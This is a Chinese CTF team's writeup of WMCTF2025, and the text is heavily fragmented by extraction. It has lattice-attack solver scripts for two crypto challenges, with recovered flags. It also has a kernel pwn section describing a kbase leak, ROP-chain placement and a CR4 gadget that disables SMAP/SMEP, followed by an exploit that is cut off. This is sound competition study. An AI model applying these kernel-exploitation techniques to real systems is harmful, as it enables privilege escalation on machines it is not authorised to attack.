<!-- 来源：https://blog.xmcve.com/2025/09/22/WMCTF2025-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2025-09-22 -->
# WMCTF2025 Writeup

> 赛事：2025WMCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2025/09/22/WMCTF2025-Writeup/
> 发布日期：2025-09-22 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 WMCTF2025 XMCVE-Polaris 战队排名第 6 。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| MNGA |

| 9692 |

| 2 |

| SU |

| 6709 |

| 3 |

| 0psu3 |

| 6709 |

| 4 |

| Syclover |

| 5769 |

| 5 |

| Vidar-Team |

| 5717 |

| 6 |

| Polaris |

| 5233 |

| 7 |

| r4kapig |

| 4712 |

| 8 |

| emmmm |

| 3815 |

| 9 |

| HNexus |

| 3801 |

| 10 |

| DAWN |

| 3741 |

## Crypto

### SplitMaster

本地测试发现拿到23组b的低24bit的可以打HNP得到key。但只有20次交互机会，于是拿10组6 + 24bit 低位(爆1位就是31bit) 以及10组24bit低位。构造这样的格

规约出b的高位，再通过 得到key。但需要注意的是，key有可能比q小，所以需要加上一个q

```python
def
 
split_master
(
B_decimal
,
 segment_bits
)
:

 
if
 
len
(
segment_bits
)
 
<
 
3
:

 
raise
 ValueError
(
"no"
)

 
 
if
 
sum
(
segment_bits
)
 
!=
 
512
:

 
raise
 ValueError
(
"no"
)

 
 n 
=
 
len
(
segment_bits
)

 found_combination 
=
 
None

 
for
 k 
in
 
range
(
n
,
1
,
-
1
)
:

 
from
 itertools 
import
 combinations
 
for
 indices 
in
 combinations
(
range
(
n
)
,
 k
)
:

 
if
 
sum
(
segment_bits
[
i
]
 
for
 i 
in
 indices
)
 
>
 
30
:

 
continue

 valid 
=
 
True

 
for
 i 
in
 
range
(
len
(
indices
)
)
:

 
for
 j 
in
 
range
(
i
+
1
,
 
len
(
indices
)
)
:

 
if
 
abs
(
indices
[
i
]
 
-
 indices
[
j
]
)
 
<=
 
1
:

 valid 
=
 
False

 
break

 
if
 
not
 valid
:

 
break

 
if
 
not
 valid
:

 
continue

 
if
 
0
 
in
 indices 
and
 
(
n
-
1
)
 
in
 indices
:

 
continue

 
if
 
any
(
segment_bits
[
i
]
>=
25
 
for
 i 
in
 indices
)
:

 
continue

 found_combination 
=
 indices
 
break

 
 
if
 found_combination 
is
 
not
 
None
:

 
break

 
 
if
 found_combination 
is
 
None
:

 
raise
 ValueError
(
"no"
)

 
 binary_str 
=
 
bin
(
B_decimal
)
[
2
:
]
.
zfill
(
512
)

 
if
 
len
(
binary_str
)
 
>
 
512
:

 
raise
 ValueError
(
"no"
)

 segments_binary 
=
 
[
]

 start 
=
 
0

 
for
 bits 
in
 segment_bits
:

 end 
=
 start 
+
 bits
 segments_binary
.
append
(
binary_str
[
start
:
end
]
)

 start 
=
 end
 
 segments_decimal 
=
 
[
int
(
segment
,
 
2
)
 
for
 segment 
in
 segments_binary
]

 
 
return
 
[
segments_decimal
[
i
]
 
for
 i 
in
 found_combination
]

def
 
get_leak31
(
gift
)
:

 leak 
=
 
bin
(
gift
[
0
]
)
[
2
:
]
.
zfill
(
6
)
 
+
 
'?'
 
+
 
bin
(
gift
[
1
]
)
[
2
:
]
.
zfill
(
24
)

 
return
 leak

def
 
get_leak24
(
gift
)
:

 leak 
=
 
bin
(
gift
[
-
1
]
)
[
2
:
]
.
zfill
(
24
)

 
return
 leak

def
 
test_leak31
(
b
,
input
)
:

 gift 
=
 split_master
(
b
,
input
)

 leak 
=
 
bin
(
gift
[
0
]
)
[
2
:
]
.
zfill
(
6
)
 
+
 
'?'
 
+
 
bin
(
gift
[
1
]
)
[
2
:
]
.
zfill
(
24
)

 
return
 leak

def
 
test_leak24
(
b
,
input
)
:

 gift 
=
 split_master
(
b
,
input
)

 leak 
=
 
bin
(
gift
[
-
1
]
)
[
2
:
]
.
zfill
(
24
)

 
return
 leak

def
 
attack
(
leaks
)
:

 n 
=
 
len
(
leaks
)

 M 
=
 Matrix
(
QQ
,
n
+
2
,
n
+
2
)

 
for
 i 
in
 
range
(
n
)
:

 M
[
i
,
i
]
 
=
 q
 
if
 i 
<
 
10
:

 M
[
-
2
,
i
]
 
=
 A
[
i
]
*
inverse
(
2
^
31
,
q
)
 
%
 q
 M
[
-
1
,
i
]
 
=
 
-
leaks
[
i
]
*
inverse
(
2
^
31
,
q
)
 
%
 q
 
else
:

 M
[
-
2
,
i
]
 
=
 A
[
i
]
*
inverse
(
2
^
24
,
q
)
 
%
 q
 M
[
-
1
,
i
]
 
=
 
-
leaks
[
i
]
*
inverse
(
2
^
24
,
q
)
 
%
 q

 bits 
=
 
512
 
-
 
24

 t 
=
 QQ
(
2
^
bits 
/
 q
)

 K 
=
 
2
^
bits

 M
[
-
2
,
-
2
]
 
=
 t
 M
[
-
1
,
-
1
]
 
=
 K
 M
[
:
,
:
10
]
 
*=
 
2
^
7

 
 
for
 line 
in
 M
.
LLL
(
)
:

 
if
 
abs
(
line
[
-
1
]
)
 
==
 K
:

 b1_high 
=
 
abs
(
line
[
0
]
)
 
//
 
2
^
7

 b1 
=
 b1_high 
*
 
2
^
31
 
+
 leaks
[
0
]

 secret 
=
 b1 
*
 inverse
(
A
[
0
]
,
q
)
 
%
 q
 
if
 isPrime
(
secret
)
 
and
 
int
(
secret
)
.
bit_length
(
)
 
==
 
512
:

 
return
 secret
 
else
:

 secret 
+=
 q
 
return
 secret
 

from
 Crypto
.
Util
.
number 
import
 
*

from
 itertools 
import
 product

from
 pwn 
import
 
*

sh 
=
 remote
(
"49.232.42.74"
,
30886
)

sh
.
recvline
(
)

q 
=
 
int
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
.
split
(
':'
)
[
-
1
]
)

print
(
f"q = 
{
q
}
"
)

input1 
=
 
b"481 6 1 24"

input2 
=
 
b"25 1 462 24"

A 
=
 
[
]

leaks_partial 
=
 
[
]

print
(
"开始获取数据"
)

for
 i 
in
 
range
(
10
)
:

 sh
.
sendlineafter
(
b">"
,
input1
)

 a 
=
 
int
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
.
split
(
':'
)
[
-
1
]
)

 gift 
=
 
eval
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
.
split
(
':'
)
[
-
1
]
)

 A
.
append
(
a
)

 leaks_partial
.
append
(
get_leak31
(
gift
)
)

for
 i 
in
 
range
(
10
)
:

 sh
.
sendlineafter
(
b">"
,
input2
)

 a 
=
 
int
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
.
split
(
':'
)
[
-
1
]
)

 gift 
=
 
eval
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
.
split
(
':'
)
[
-
1
]
)

 A
.
append
(
a
)

 leaks_partial
.
append
(
get_leak24
(
gift
)
)

 

print
(
"数据获取完毕"
)

combos 
=
 
[
'0'
,
 
'1'
]

num_brute_force 
=
 
10

all_combos 
=
 product
(
combos
,
 repeat
=
num_brute_force
)

print
(
f"开始对前 
{
num_brute_force
}
 组数据进行爆破..."
)

for
 current_combos 
in
 all_combos
:

 leaks_for_attack 
=
 
[
0
]
 
*
 
len
(
leaks_partial
)

 
 
# 填充要爆破的数据集

 
for
 i 
in
 
range
(
num_brute_force
)
:

 combo 
=
 current_combos
[
i
]

 complete_bin 
=
 leaks_partial
[
i
]
.
replace
(
'?'
,
 combo
)

 leaks_for_attack
[
i
]
 
=
 
int
(
complete_bin
,
 
2
)

 
 
# 填充剩余的leaks

 
for
 i 
in
 
range
(
num_brute_force
,
 
len
(
leaks_partial
)
)
:

 leaks_for_attack
[
i
]
 
=
 
int
(
leaks_partial
[
i
]
,
 
2
)

 
 found_key 
=
 attack
(
leaks_for_attack
)

 test_b1 
=
 
[
A
[
i
]
 
*
 found_key 
%
 q 
for
 i 
in
 
range
(
10
)
]

 
if
 
all
(
test_leak31
(
test_b1
[
i
]
,
[
481
,
6
,
1
,
24
]
)
 
==
 leaks_partial
[
i
]
 
for
 i 
in
 
range
(
10
)
)
:

 
print
(
found_key
)

 sh
.
sendlineafter
(
b"the key to the flag is: "
,
str
(
found_key
)
.
encode
(
)
)

 
print
(
sh
.
recvline
(
)
.
strip
(
)
.
decode
(
)
)

 
# WMCTF{Th3_d1ff1culty_Is_up_t0_y0u}
```

### IShowSplit

通过给出的gift可以把key写作 其中 约182bit， 约200bit， 约100bit，不过 gift 似乎是用来验证求出的key是否正确的。

给出10组 其中

取两组消去key，再把s展开 记 ，利用9个消去key的式子构造格。其中

```python
def
 
split_master
(
B_decimal
,
 segment_bits
)
:

 
if
 
len
(
segment_bits
)
 
<
 
3
:

 
raise
 ValueError
(
"no"
)

 
 
if
 
sum
(
segment_bits
)
 
!=
 
512
:

 
raise
 ValueError
(
"no"
)

 
 n 
=
 
len
(
segment_bits
)

 found_combination 
=
 
None

 
for
 k 
in
 
range
(
n
,
1
,
-
1
)
:

 
from
 itertools 
import
 combinations
 
for
 indices 
in
 combinations
(
range
(
n
)
,
 k
)
:

 
if
 
sum
(
segment_bits
[
i
]
 
for
 i 
in
 indices
)
 
>
 
30
:

 
continue

 valid 
=
 
True

 
for
 i 
in
 
range
(
len
(
indices
)
)
:

 
for
 j 
in
 
range
(
i
+
1
,
 
len
(
indices
)
)
:

 
if
 
abs
(
indices
[
i
]
 
-
 indices
[
j
]
)
 
<=
 
1
:

 valid 
=
 
False

 
break

 
if
 
not
 valid
:

 
break

 
if
 
not
 valid
:

 
continue

 
if
 
0
 
in
 indices 
and
 
(
n
-
1
)
 
in
 indices
:

 
continue

 
 
if
 
any
(
segment_bits
[
i
]
>=
25
 
for
 i 
in
 indices
)
:

 
continue

 found_combination 
=
 indices
 
break

 
 
if
 found_combination 
is
 
not
 
None
:

 
break

 
 
if
 found_combination 
is
 
None
:

 
raise
 ValueError
(
"no"
)

 
 binary_str 
=
 
bin
(
B_decimal
)
[
2
:
]
.
zfill
(
512
)

 
if
 
len
(
binary_str
)
 
>
 
512
:

 
raise
 ValueError
(
"no"
)

 segments_binary 
=
 
[
]

 start 
=
 
0

 
for
 bits 
in
 segment_bits
:

 end 
=
 start 
+
 bits
 segments_binary
.
append
(
binary_str
[
start
:
end
]
)

 start 
=
 end
 
 segments_decimal 
=
 
[
int
(
segment
,
 
2
)
 
for
 segment 
in
 segments_binary
]

 
 
return
 
[
segments_decimal
[
i
]
 
for
 i 
in
 found_combination
]

p
=
7159749741429322755131240146118071759513715820993285825839372472474407666017557572129271731613358007058734527689330441569348431807180112353088919340436347

A
=
[
6099484397780065687822398499925956660167123649401003086450429553387635127108172239381711192830201627868739985455478039493705929385423995630816089813826652
,
 
89722133899180146464100891510163842168405798298452823483063318133678868709451123173510945333104825653032959450315649783796310151123989041792721415722484
,
 
6852373640840439902263069245352036561377612959731529442657261290464193432386684112062098796260781796040393491512167644773780010990517598995340849012156752
,
 
905572447043025859658716967933649489546055535993585428025481014254600350130412634867260097168151503405254514553766823286383565893018173373564554336056693
,
 
4619203611445979770240267215110891760841947947738244443460262136009336416179092898214434705455167036725713675890810610700106198084790551650093160195275702
,
 
3069238570521651083095142261917310941562970802732278543454193591033820858125892411024150728211080137659037098102856608536404922668196774692048992081648551
,
 
2072290141156875572599510174743549619222963372822414855220494223803795956351998912692844952044029330311821434784805742487737048376693843981146845532811418
,
 
4118630348835299974900731058046317343585580076694977535798202938226187304960635726712385771299418425062431822315135332845240129948946520330840063372710812
,
 
5494897767679702083905262716715474988716617413297387287978901109122932238365802120197755794026314539468927208231771384572456104728695543349076171476106692
,
 
5242904898120293050194404817363504806316489104114848367489798169501727630568797399722291273601688449269113866312614390323808528035310223034076071688527093
]

B
=
[
2225881589521184173065274225912017053067069649965432632423136697355986574624766674385247816885344883664964124555071710934403200036986056742665338710501199
,
 
6648320309177586281256682217887823816445310746588184022611740437856487828841524257412678979289757558617628247133981523476180196883192489542467687175493866
,
 
1368643343865975119970439821808519233195197253476459608302319415282308653927922072355125801570423137124789823080768464141261145798676583005521122600184021
,
 
4757972435898893943050634851470164873875968802674701938325764517462502213399385660925464222079964582272246709905040569303916540860368398046797311634207119
,
 
3491493600654315810383896038657359020801782746573223354229968950004336723011925225140197224620617196713846979463196337854602425927920594332253840267066287
,
 
5812910599586334226756848369194045700041602130860303332014243049211324518168755764068940745746358136899818045819591702608213306673108319488577075164061902
,
 
5286480909173195769260613883921498519696474112632193807758953252056528658290642833837928174403014629586637399671995087032742056865191425515352773317139947
,
 
5990084243427240363832897819696345106790895509165460228212982648304258173654753003702718799678678397988011691031933597893892134441380835867546094903910961
,
 
4657207884013678545225122398830559190905549085156416548267023047411835416409008088567237198440378272503925106822333599825940007094045484876222921444207859
,
 
4337342732185682149995046884384392099143035562597116814453255157188836395606408153375003404584342070812600880379801960599561396105172991519802949392096959
]

R
=
[
[
5437342344417526961447037102420381576182242917002824736531383988448576795401348337669838142255293777506485879415403692176729738237621696959342977281065396
,
 
118207420592466754679295752653401966487038067694232692642557897325071960359432451312279399266748403346434433562012104799520263992802423378954266828804131
,
 
7096197247368703535624516822532525663824053041765748785834200261711792994365801659587654582314309510718479268191354720373426303224114439156530646421389487
]
,
 
[
2048337393654342724878996996835462937898615364747266814141518152181142819685131064444737246705773125581643549980403948577060721913752092536246991248488798
,
 
4032915799560554709639638304258383923016302450145031749214368211030759499850002173909365184297695024196808815382820437454460747458506629192382539028901160
,
 
4232871593307892145191764881832084004817150942430800176840205014538991625057835110518374643680800074286367340775128361231313202429848296012489919924979266
]
,
 
[
2553386960937591100090865827289064489951927968995578370310341693487902315425241611375327831218812187817696136311487587016400127802098102736127873401818913
,
 
5823670592022005462447151598758745521401539301567430301030393638437006554138239970651467866637510447017480176716140423825242961163243963505222273874838613
,
 
5774084025457416187346689800934856256827564486310334723289121828349816917057440353481035763960569668502226684658505097070668779989218703360744064625684871
]
,
 
[
7046572309712543369992700561219588655579833588142366002445356785295649361641707579997338719645976088701747288198545152391667165237528203051491380206476100
,
 
3086411743880543388057778894558929465483005347509988210044202022882123069984407733408405454699097438747656268706316626496116194702187510362704226701362680
,
 
3824920704333716278162115284149190730865231866245771161577917822721893196275454552093227654236325852790896150665403865418453038676291626669950621607864235
]
,
 
[
6760618245898750953819376194151632666239738960636983938459565687242233704064651489179662554150497876748082273757875418325340597777457003363001123655534527
,
 
4343397856990866281857795612386217816895468511981051731094731266904611655944226707430233814074001565540730803579725372227013575628572646210241319814714476
,
 
7126011694277861782468567565693664008866580617261568379233477615778205440306291716911745585348838954153812439519950532595352182974188212855768277246923419
]
,
 
[
2953923187831173071776186551032070259914505167253362070557203382982396081492190509064486405525934004929672640497574202986456906310807830423216504796476927
,
 
1345669062441589204474792668690191778211085836386374497142860395037294956095491918997725669029150439803057766748915079527876461488078624845798404978671362
,
 
6975771805724338057550497476188442963101655123133481610941634405619501180059972427132933469246923537067484663454770321483398210207386857564548399452193784
]
,
 
[
613595431074082703746546668753146025816666490902587228756275516028887275638378432031652661608234989583525385999489844534573227312653028029927921272453512
,
 
4123105910746992373978630252040464408125059102592223292674058753777019714209155710896007043366563874898777820917476610249503568925138753611543704471760303
,
 
989555937865263901715230959831678853496396994080634488540356871394920097958240471950255879798889334377502384605373832255522749450694078070958912976709214
]
,
 
[
5535837862012327812765107969360670846116191751375838521859633639946929019321243840486291205554534270213183060274542457089991919161794065714297577071253492
,
 
2217022003356883793255174224244083193207752640022692463419248286782028965975927441224003452590436406144452759467937867082143500151445862797223973537424326
,
 
4169012965258555766659454909927125486691566973583123755296718808398491419295598806865374588756721952326039465076613735671092746736038930739233766233317746
]
,
 
[
2460973952017922432127354291027776825014962112677929880673566789249322210046943034298740329681812324994822480424953136978723367413424675867422535483400994
,
 
6525560390886316331291464628669910149125483607726248566635546904534294626062586662528213108239725365594595677881216065984903337839878980240035564934046552
,
 
5267455846476800778837810675968652912499902190539148131941469838044707979168868352552242860860469415418625601143261920057498327632704722410629571902757207
]
,
 
[
2836101201606404086963674515196242099981794676200180367684860793033271859982764426617335526949325589855895823167197136257361757221153866636871210172909499
,
 
2905746791428321890819637325300810834453495282574466482434863215508033662223795925912808993026408194967015679126821486382496994000126841698935066307107806
,
 
6179734411062461009407000122687973511105948755170244204181450729410647901986426188970783453277592832386486628788023466433324078852891442496360969724173650
]
]

gift
=
[
841309
,
 
840
]

C 
=
 
[
(
A
[
i
]
 
*
 B
[
0
]
 
-
 A
[
0
]
 
*
 B
[
i
]
)
 
%
 p 
for
 i 
in
 
range
(
1
,
 
10
)
]

K 
=
 
2
^
256

M 
=
 Matrix
(
ZZ
,
40
,
40
)

for
 i 
in
 
range
(
9
)
:

 M
[
i
,
i
]
 
=
 p
 M
[
-
1
,
i
]
 
=
 C
[
i
]

 

for
 i 
in
 
range
(
9
,
39
)
:

 
if
 i 
%
 
3
 
==
 
0
:

 M
[
i
,
i
]
 
=
 
2
^
192

 
if
 i 
%
 
3
 
==
 
1
:

 M
[
i
,
i
]
 
=
 
2
^
128

 
if
 i 
%
 
3
 
==
 
2
:

 M
[
i
,
i
]
 
=
 
1

M
[
-
1
,
-
1
]
 
=
 K
num_l 
=
 
9
 
# 列 0..8 对应 l1..l9

num_k 
=
 
30
 
# 列 9..38 对应 k_{0,1..3}, k_{1,1..3}, ..., k_{9,1..3}

# 列索引映射：样本 s (0..9), j (0..2)

def
 
col_idx
(
s
,
 j
)
:

 
return
 num_l 
+
 s
*
3
 
+
 j 
# s=0 -> cols 9,10,11 ; s=1 -> 12,13,14 ; ... s=9 -> 36,37,38

# 1) 填 k_{0,*} 行中的前 9 列：这些行是行索引 = col_idx(0,j)

# 对应矩阵元素 M[row, c] = A[c+1] * R[0][j] (c=0..8 对应 A1..A9)

for
 j 
in
 
range
(
3
)
:
 
# j = 0,1,2 对应 k_{0,1..3}

 row 
=
 col_idx
(
0
,
 j
)

 
for
 c 
in
 
range
(
num_l
)
:
 
# c = 0..8 对应 l1..l9

 
# 注意：A[0] 是 A0；A1..A9 在 A[1]..A[9]

 M
[
row
,
 c
]
 
=
 Integer
(
A
[
c
+
1
]
 
*
 R
[
0
]
[
j
]
)

# 2) 填每个 i=1..9 的 k_{i,*} 行：这些行是 row = col_idx(i, j)

# 在这些行的第 (i-1) 列 放 -A0 * R[i][j]

# 其余前9列为0（已初始化为0）

for
 i 
in
 
range
(
1
,
 
10
)
:
 
# i = 1..9

 
for
 j 
in
 
range
(
3
)
:
 
# j = 0..2

 row 
=
 col_idx
(
i
,
 j
)

 col 
=
 i 
-
 
1
 
# l_i 对应列 index i-1

 M
[
row
,
 col
]
 
=
 Integer
(
-
 A
[
0
]
 
*
 R
[
i
]
[
j
]
)

M
[
:
,
:
9
]
 
*=
 
2
^
1000

res 
=
 M
.
LLL
(
)
[
0
]
[
9
:
-
1
]

K 
=
 
[
]

for
 i 
in
 
range
(
len
(
res
)
)
:

 
if
 i 
%
 
3
 
==
 
0
:

 k 
=
 
abs
(
res
[
i
]
)
 
//
 
2
^
192

 K
.
append
(
k
)

 
if
 i 
%
 
3
 
==
 
1
:

 k 
=
 
abs
(
res
[
i
]
)
 
//
 
2
^
128

 K
.
append
(
k
)

 
if
 i 
%
 
3
 
==
 
2
:

 k 
=
 
abs
(
res
[
i
]
)

 K
.
append
(
k
)

k01
,
k02
,
k03 
=
 K
[
:
3
]

r01
,
r02
,
r03 
=
 R
[
0
]

key 
=
 
(
B
[
0
]
 
-
 
(
r01
*
k01 
+
 r02
*
k02 
+
 r03
*
k03
)
 
%
 p
)
 
*
 inverse
(
A
[
0
]
,
p
)
 
%
 p

assert
 split_master
(
key
,
[
182
,
20
,
200
,
10
,
100
]
)
 
==
 gift
flag
=
"WMCTF{"
+
md5
(
str
(
key
)
.
encode
(
)
)
.
hexdigest
(
)
+
"}"

print
(
flag
)

# WMCTF{ed27074de5c476e67328e04b6e27a5b8}
```

## PWN

### wm_easyker

一次内核任意地址读+清空寄存器然后标准栈迁移

栈迁移 ret2I_Dont_Know

先任意地址读 IDT table 泄漏 kbase ，然后观察如下代码片段：

```cpp
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100000
 
/
 
0x1000
;
 i
++
)
 
{

 
strcpy
(
buf
+
i
*
0x1000
,
 
"XiaozaYaPwner"
)
;
 

}

for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x100
;
 i
++
)
 
{

 
if
 
(
prctl
(
PR_SET_NAME
,
 buf
,
 
0
,
 
0
,
 
0
)
 
!=
 
0
)
 
{

 
err_exit
(
"cannot set name"
)
;

 
}

}
```

免责声明： 赛后测试发现似乎跟 prctl 没啥关系，脚本中的东西似乎在内核态都会有两份映射，一份在直接映射区，一分在 0xffffffffxxxxxxxx 。我把 prctl 去掉相关数据还是会被映射上去【其实以前搜索字符串的时候有时就会出现这种情况】 具体原理请读者仔细研究，这里仅仅从漏洞利用的角度，知道其存在映射即可。不知道是其 qemu 等原因，还是 linux kernel 的机制就这样

免责声明：

赛后测试发现似乎跟 prctl 没啥关系，脚本中的东西似乎在内核态都会有两份映射，一份在直接映射区，一分在 0xffffffffxxxxxxxx 。我把 prctl 去掉相关数据还是会被映射上去【其实以前搜索字符串的时候有时就会出现这种情况】

具体原理请读者仔细研究，这里仅仅从漏洞利用的角度，知道其存在映射即可。不知道是其 qemu 等原因，还是 linux kernel 的机制就这样

上述代码会产生如下效果：

```php
gef
>
 search
-
pattern XiaozaYaPwner

[
+
]
 Searching 
for
 
'XiaozaYaPwner'
 in whole memory

[
+
]
 
In
 
(
0xffff9c6382b77000
-
0xffff9c6382c00000
 
[
rw
-
]
 
(
0x89000
 bytes
)

 
0xffff9c6382b91628
:
 
58
 
69
 
61
 
6
f 
7
a 
61
 
59
 
61
 
50
 
77
 
6
e 
65
 
72
 
00
 
00
 
00
 
|
 
XiaozaYaPwner
...
 
|

[
+
]
 
0xffff9c638ca00000
-
0xffff9c639fe00000
 is skipped due to 
size
 
(
0x13400000
)
 
>=
 
MAX_REGION_SIZE
 
(
0x10000000
)

[
+
]
 
In
 
(
0xffffffff9ae00000
-
0xffffffff9b000000
 
[
rw
-
]
 
(
0x200000
 bytes
)

 
0xffffffff9ae87050
:
 
58
 
69
 
61
 
6
f 
7
a 
61
 
59
 
61
 
50
 
77
 
6
e 
65
 
72
 
00
 ff 
ff
 
|
 
XiaozaYaPwner
...
 
|

...
...

 
0xffffffff9aeff050
:
 
58
 
69
 
61
 
6
f 
7
a 
61
 
59
 
61
 
50
 
77
 
6
e 
65
 
72
 
00
 ff 
ff
 
|
 
XiaozaYaPwner
...
 
|

gef
>
 kbase

[
+
]
 Wait 
for
 memory scan
kernel text
:
 
0xffffffff98800000
-
0xffffffff99a00000
 
(
0x1200000
 bytes
)

kernel rodata
:
 
0xffffffff99a00000
-
0xffffffff9a0aa000
 
(
0x6aa000
 bytes
)

kernel data
:
 
0xffffffff9a0aa000
-
0xffffffff9ace5000
 
(
0xc3b000
 bytes
)

gef
>
 v2p 
0xffffffff9aece050

Virt
:
 
0xffffffff9aece050
 
->
 
Phys
:
 
0xcace050

gef
>
 p2v 
0xcace050

Phys
:
 
0xcace050
 
->
 
Virt
:
 
0xffff9c638cace050

Phys
:
 
0xcace050
 
->
 
Virt
:
 
0xffffffff9aece050

Total 
2
 results are found

gef
>
 vmmap

0xffffffff98800000
-
0xffffffff99a00000
 
0x000000000a400000
-
0x000000000b600000
 
0x1200000
 
0x200000
 
9
 
[
R
-
X
 
KERN
 
ACCESSED
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel text

0xffffffff99a00000
-
0xffffffff9a000000
 
0x000000000b600000
-
0x000000000bc00000
 
0x600000
 
0x200000
 
3
 
[
R
--
 
KERN
 
ACCESSED
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel rodata_0

0xffffffff9a000000
-
0xffffffff9a0aa000
 
0x000000000bc00000
-
0x000000000bcaa000
 
0xaa000
 
0x1000
 
170
 
[
R
--
 
KERN
 
ACCESSED
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel rodata_1

0xffffffff9a0aa000
-
0xffffffff9a200000
 
0x000000000bcaa000
-
0x000000000be00000
 
0x156000
 
0x1000
 
342
 
[
RW
-
 
KERN
 
ACCESSED
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel data_0

0xffffffff9a200000
-
0xffffffff9aa00000
 
0x000000000be00000
-
0x000000000c600000
 
0x800000
 
0x200000
 
4
 
[
RW
-
 
KERN
 
ACCESSED
 
DIRTY
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel data_0

0xffffffff9aa00000
-
0xffffffff9ace5000
 
0x000000000c600000
-
0x000000000c8e5000
 
0x2e5000
 
0x1000
 
741
 
[
RW
-
 
KERN
 
ACCESSED
 
DIRTY
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 kernel data end

0xffffffff9ace5000
-
0xffffffff9ace6000
 
0x000000000c8e5000
-
0x000000000c8e6000
 
0x1000
 
0x1000
 
1
 
[
R
--
 
KERN
 
ACCESSED
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 map0

0xffffffff9ace6000
-
0xffffffff9ae00000
 
0x000000000c8e6000
-
0x000000000ca00000
 
0x11a000
 
0x1000
 
282
 
[
RW
-
 
KERN
 
ACCESSED
 
DIRTY
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 map1

0xffffffff9ae00000
-
0xffffffff9b000000
 
0x000000000ca00000
-
0x000000000cc00000
 
0x200000
 
0x200000
 
1
 
[
RW
-
 
KERN
 
ACCESSED
 
DIRTY
 
GLOBAL
]
 
<=
===
===
===
===
===
===
===
===
===
===
=
 
>
_
<
 target_map
```

映射了一块内存，保存着用户态设置的数据，但是观察可以发现 kernel data | map0 | map1 | target_map 是连续的，所以在泄漏了 kbase 后就可以预测 target_map 的地址，所以可以在 target_map 上放置 rop chain

这里让我想到了 mmap 映射的逻辑

这里让我想到了 mmap 映射的逻辑

ret2usr

可以栈迁移后就是寻找 gadget 构造 rop chain 逃逸 jail 了，但是我发现很多 gadget 都找不到，最后找到如下有趣的 gadget ：

```nasm
0xffffffff81efe18a
: mov 
cr4
,
rbx

 
0xffffffff81efe18d
: test 
rdx
,
rdx

 
0xffffffff81efe190
: je 
0xffffffff81efe1a9

 
0xffffffff81efe192
: mov 
rsi
,QWORD PTR 
[
rdx
]

 
0xffffffff81efe195
: mov 
rdi
,QWORD PTR 
[
rdx
+
0x8
]

 
0xffffffff81efe199
: mov 
rcx
,
0x200

 
0xffffffff81efe1a0
: rep movs QWORD PTR 
es
:
[
rdi
]
,QWORD PTR 
ds
:
[
rsi
]

 
0xffffffff81efe1a3
: mov 
rdx
,QWORD PTR 
[
rdx
+
0x10
]

 
0xffffffff81efe1a7
: jmp 
0xffffffff81efe18d

 
0xffffffff81efe1a9
: jmp 
r8
```

可以看到如果我们提前设置好 rbx | rdx | r8 ，就可以先关闭 smap|smep ，然后直接 jmp 到用户态，从而避免 gadget 的寻找

exploit

最后 exploit 如下：

```cpp
#
define
 
_GNU_SOURCE

#
include
 
<stdio.h>

#
include
 
<unistd.h>

#
include
 
<stdlib.h>

#
include
 
<fcntl.h>

#
include
 
<signal.h>

#
include
 
<string.h>

#
include
 
<stdint.h>

#
include
 
<sys/mman.h>

#
include
 
<sys/syscall.h>

#
include
 
<sys/ioctl.h>

#
include
 
<sched.h>

#
include
 
<ctype.h>

#
include
 
<pthread.h>

#
include
 
<sys/types.h>

#
include
 
<sys/sem.h>

#
include
 
<semaphore.h>

#
include
 
<poll.h>

#
include
 
<sys/ipc.h>

#
include
 
<sys/msg.h>

#
include
 
<sys/shm.h>

#
include
 
<sys/wait.h>

#
include
 
<sys/socket.h>

#
include
 
<sys/prctl.h>

#
define
 
REDS
 
"\033[31m\033[1m"

#
define
 
REDE
 
"\033[0m"

#
define
 
fail_exit
(
msg
)
 
{
 
printf
(
REDS
"[Error %s, %d line, %s]: %s\n"
REDE
,
 
\

 
__FUNCTION__
,
 
__LINE__
,
 
__FILE__
,
 msg
)
;
\

 
exit
(
-
1
)
;
 
}

void
 
err_exit
(
char
 
*
msg
)
 
{

 
perror
(
msg
)
;

 
sleep
(
2
)
;

 
exit
(
EXIT_FAILURE
)
;

}

void
 
info
(
char
 
*
msg
)
 
{

 
printf
(
"\033[32m\033[1m[+] %s\n\033[0m"
,
 msg
)
;

}

void
 
hexx
(
char
 
*
msg
,
 size_t value
)
 
{

 
printf
(
"\033[32m\033[1m[+] %s: %#lx\n\033[0m"
,
 msg
,
 value
)
;

}

void
 
binary_dump
(
char
 
*
desc
,
 
void
 
*
addr
,
 
int
 len
)
 
{

 
uint64_t
 
*
buf64 
=
 
(
uint64_t
 
*
)
 addr
;

 
uint8_t
 
*
buf8 
=
 
(
uint8_t
 
*
)
 addr
;

 
if
 
(
desc 
!=
 
NULL
)
 
{

 
printf
(
"\033[33m[*] %s:\n\033[0m"
,
 desc
)
;

 
}

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 len 
/
 
8
;
 i 
+=
 
4
)
 
{

 
printf
(
" %04x"
,
 i 
*
 
8
)
;

 
for
 
(
int
 j 
=
 
0
;
 j 
<
 
4
;
 j
++
)
 
{

 i 
+
 j 
<
 len 
/
 
8
 
?
 
printf
(
" 0x%016lx"
,
 buf64
[
i 
+
 j
]
)
 
:
 
printf
(
" "
)
;

 
}

 
printf
(
" "
)
;

 
for
 
(
int
 j 
=
 
0
;
 j 
<
 
32
 
&&
 j 
+
 i 
*
 
8
 
<
 len
;
 j
++
)
 
{

 
printf
(
"%c"
